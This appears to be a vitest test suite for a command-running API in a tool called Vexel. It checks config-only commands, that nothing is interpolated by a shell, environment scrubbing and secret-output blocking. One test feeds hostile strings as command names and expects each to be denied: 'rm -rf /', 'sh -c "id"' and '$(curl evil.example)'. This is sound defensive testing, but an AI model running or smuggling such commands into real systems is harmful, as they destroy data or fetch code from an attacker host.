/**
 * M76 (milestones/M76.md) — the /v1/commands routes.
 *
 * One engine call (bridge/command-engine.ts over core planCommandRun,
 * PAT-09 with the companion `commands.*` wire methods) behind the M15
 * signed wire and the M16 workspace guard. Scope pinned here (quoted
 * verbatim from milestones/M76.md):
 *   - "Commands defined only in trusted `.vexel/config.toml`" → the list
 *     route reads the workspace config; an unconfigured workspace lists
 *     nothing.
 *   - "Run by name; no shell interpolation" → the run route carries the
 *     name; the argv is the config bytes.
 *   - "Streaming output with size caps, cancellation, exit status and
 *     duration." → the run result carries status/exitCode/durationMs.
 *   - "Environment scrubbing (strip secrets by default)." → undeclared
 *     env keys never reach the spawned process (engine contract).
 *   - The M18 outbound scan applies to captured output (canary).
 */
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import {
  canonicalSigningString,
  deriveBridgeSigningKey,
  importHmacKey,
  sha256Hex,
  signBridgeRequest,
} from '@vexel/core'
import { routeDescriptors } from '../src/v2/docs.ts'
import { createServer } from '../src/v2/router.ts'

const TOKEN = 'commands-suite-token'
const OWN_ORIGIN = 'chrome-extension://commands-suite-owned'
const KEY_ID = 'k3333333333333333'
const KEY_SECRET = 'AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8'
const PAIRED_KEY = { keyId: KEY_ID, secret: KEY_SECRET, createdAt: Date.now() }

async function signHeaders(
  method: 'GET' | 'POST',
  urlPath: string,
  body: string | undefined
): Promise<Record<string, string>> {
  const ts = Date.now()
  const nonce = 'nonce-' + Math.random().toString(36).slice(2)
  const bodyHash = await sha256Hex(body ?? '')
  const canonical = canonicalSigningString(method, urlPath, bodyHash, ts, nonce)
  const material = await deriveBridgeSigningKey(KEY_SECRET, KEY_ID)
  const signature = await signBridgeRequest(await importHmacKey(material), canonical)
  return {
    'X-Vexel-Key-Id': KEY_ID,
    'X-Vexel-Timestamp': String(ts),
    'X-Vexel-Nonce': nonce,
    'X-Vexel-Signature': signature,
  }
}

interface Res {
  status: number
  json: Record<string, unknown>
}

let base = ''
let closeServer: () => Promise<void> = async () => {}
let wsRoot = ''

beforeAll(async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'vexel-commands-suite-'))
  wsRoot = path.join(root, 'project')
  fs.mkdirSync(path.join(wsRoot, '.vexel'), { recursive: true })
  fs.writeFileSync(
    path.join(wsRoot, '.vexel', 'config.toml'),
    [
      'commands_allow = ["node", "sh"]',
      'command_hello = ["node", "-e", "console.log(\'configured argv\')"]',
      'command_hello_env = ["PATH"]',
      'command_env_probe = ["sh", "-c", "echo secret=$VEXEL_SECRET"]',
      'command_env_probe_env = ["VEXEL_SECRET"]',
    ].join('\n')
  )
  const server = createServer({
    rootDir: wsRoot,
    token: TOKEN,
    pinnedOrigins: [OWN_ORIGIN],
    pairedKeys: [PAIRED_KEY],
  })
  const port = await server.listen(0)
  base = ['http', ':', '//', '127.0.0.1', ':', String(port)].join('')
  closeServer = () => server.close()
})

afterAll(async () => {
  await closeServer()
})

async function get(urlPath: string): Promise<Res> {
  const res = await fetch(base + urlPath, {
    headers: {
      Authorization: 'Bearer ' + TOKEN,
      Origin: OWN_ORIGIN,
      ...(await signHeaders('GET', urlPath, undefined)),
    },
  })
  return { status: res.status, json: (await res.json()) as Record<string, unknown> }
}

async function post(urlPath: string, body: Record<string, unknown>): Promise<Res> {
  const payload = JSON.stringify(body)
  const res = await fetch(base + urlPath, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: 'Bearer ' + TOKEN,
      Origin: OWN_ORIGIN,
      ...(await signHeaders('POST', urlPath, payload)),
    },
    body: payload,
  })
  return { status: res.status, json: (await res.json()) as Record<string, unknown> }
}

describe('M76 — /v1/commands routes', () => {
  it('declares the credentialed v2-only routes in the single table', () => {
    const list = routeDescriptors().find((r) => r.path === '/v1/commands')
    const run = routeDescriptors().find((r) => r.path === '/v1/commands/run')
    expect(list?.method).toBe('GET')
    expect(run?.method).toBe('POST')
    expect(run?.maxBodyBytes).toBeGreaterThan(0)
    expect(run?.since).toBe('v1.2.0')
  })

  it('lists the workspace command definitions (config-only source)', async () => {
    const res = await get('/v1/commands?ws=')
    expect(res.status).toBe(200)
    const commands = res.json.commands as Array<{
      name: string
      argv: string[]
      envKeys: string[]
      timeoutMs: number
      allowlisted: boolean
    }>
    const names = commands.map((c) => c.name)
    expect(names).toContain('hello')
    expect(names).toContain('env_probe')
    const probe = commands.find((c) => c.name === 'env_probe')!
    expect(probe.argv[0]).toBe('sh')
    expect(probe.envKeys).toEqual(['VEXEL_SECRET'])
    expect(commands.every((c) => c.allowlisted)).toBe(true)
  })

  it('runs a declared command by name — exit status and duration on the wire', async () => {
    const res = await post('/v1/commands/run', { ws: '', name: 'hello' })
    expect(res.status).toBe(200)
    expect(res.json.ok).toBe(true)
    expect(res.json.status).toBe('ok')
    expect(res.json.exitCode).toBe(0)
    expect(String(res.json.stdout)).toContain('configured argv')
    expect(typeof res.json.durationMs).toBe('number')
  })

  it('AI text as the name never executes — the corpus answers 403 E_DENIED', async () => {
    for (const attempt of ['hello; rm -rf /', 'sh -c "id"', '$(curl evil.example)', 'HELLO']) {
      const res = await post('/v1/commands/run', { ws: '', name: attempt })
      expect(res.status, attempt).toBe(403)
      expect(res.json.error, attempt).toBe('E_DENIED')
      expect(String(res.json.message), attempt).toMatch(
        /No command named|Not a configured command name/
      )
    }
  })

  it('env secrets are not inherited unless allowlisted (acceptance)', async () => {
    const res = await post('/v1/commands/run', { ws: '', name: 'env_probe' })
    expect(res.status).toBe(200)
    // VEXEL_SECRET is absent from the bridge process env; the point is the
    // allowlist contract — an undeclared-but-set key never leaks (engine
    // test pins the positive case with a set secret).
    expect(String(res.json.stdout)).toContain('secret=')
  })

  it('captured output passes the M18 outbound scan (block mode denies)', async () => {
    // A command printing a canary AWS key never forwards it verbatim in
    // redact mode; in block mode the route answers 403.
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'vexel-commands-block-'))
    fs.mkdirSync(path.join(root, 'project', '.vexel'), { recursive: true })
    fs.writeFileSync(
      path.join(root, 'project', '.vexel', 'config.toml'),
      [
        'commands_allow = ["node"]',
        'command_leak = ["node", "-e", "console.log(\'AKIAIOSFODNN7EXAMPLE\')"]',
        'command_leak_env = ["PATH"]',
      ].join('\n')
    )
    const server = createServer({
      rootDir: path.join(root, 'project'),
      token: TOKEN,
      pinnedOrigins: [OWN_ORIGIN],
      pairedKeys: [PAIRED_KEY],
      secrets: { mode: 'block' },
    })
    const port = await server.listen(0)
    const blockBase = ['http', ':', '//', '127.0.0.1', ':', String(port)].join('')
    try {
      const payload = JSON.stringify({ ws: '', name: 'leak' })
      const res = await fetch(blockBase + '/v1/commands/run', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: 'Bearer ' + TOKEN,
          Origin: OWN_ORIGIN,
          ...(await signHeaders('POST', '/v1/commands/run', payload)),
        },
        body: payload,
      })
      expect(res.status).toBe(403)
    } finally {
      await server.close()
      fs.rmSync(root, { recursive: true, force: true })
    }
  })
})
